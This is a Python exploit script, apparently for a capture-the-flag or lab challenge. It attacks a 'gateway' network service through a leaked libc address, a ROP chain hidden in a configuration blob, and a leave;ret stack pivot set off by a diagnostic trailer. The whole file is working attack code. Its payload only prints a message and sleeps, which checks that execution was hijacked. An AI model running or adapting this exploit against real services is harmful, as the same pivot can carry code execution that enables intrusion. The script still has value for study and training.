import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test():
    host, port = get_target()
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    ret = libc_base + 0x29139
    puts_addr = libc_base + 0x80e50
    sleep_addr = libc_base + 0xea570
    leave_ret = libc_base + 0x4da83

    msg = b"HELLO_FROM_PUTS\x00"
    msg_addr = blob_addr + 0x10

    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(msg)] = msg

    fake_rbp = blob_addr + 0x100
    rop = [
        blob_addr + 0x180,  # dummy RBP
        ret,                # alignment
        pop_rdi,            # pop rdi ; ret
        msg_addr,           # arg: msg_addr
        puts_addr,          # call puts
        pop_rdi,
        5,                  # sleep 5 seconds
        sleep_addr,
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x100:0x100+len(rop_bytes)] = rop_bytes

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    print("[*] Trailer sent! Waiting for response or close...")
    t0 = time.time()
    try:
        res = s.recv(1024)
        dt = time.time() - t0
        print(f"[*] Closed after {dt:.3f}s: {repr(res)}")
    except socket.timeout:
        print("[!] TIMEOUT! It reached sleep! puts was executed!")
    s.close()

if __name__ == '__main__':
    test()
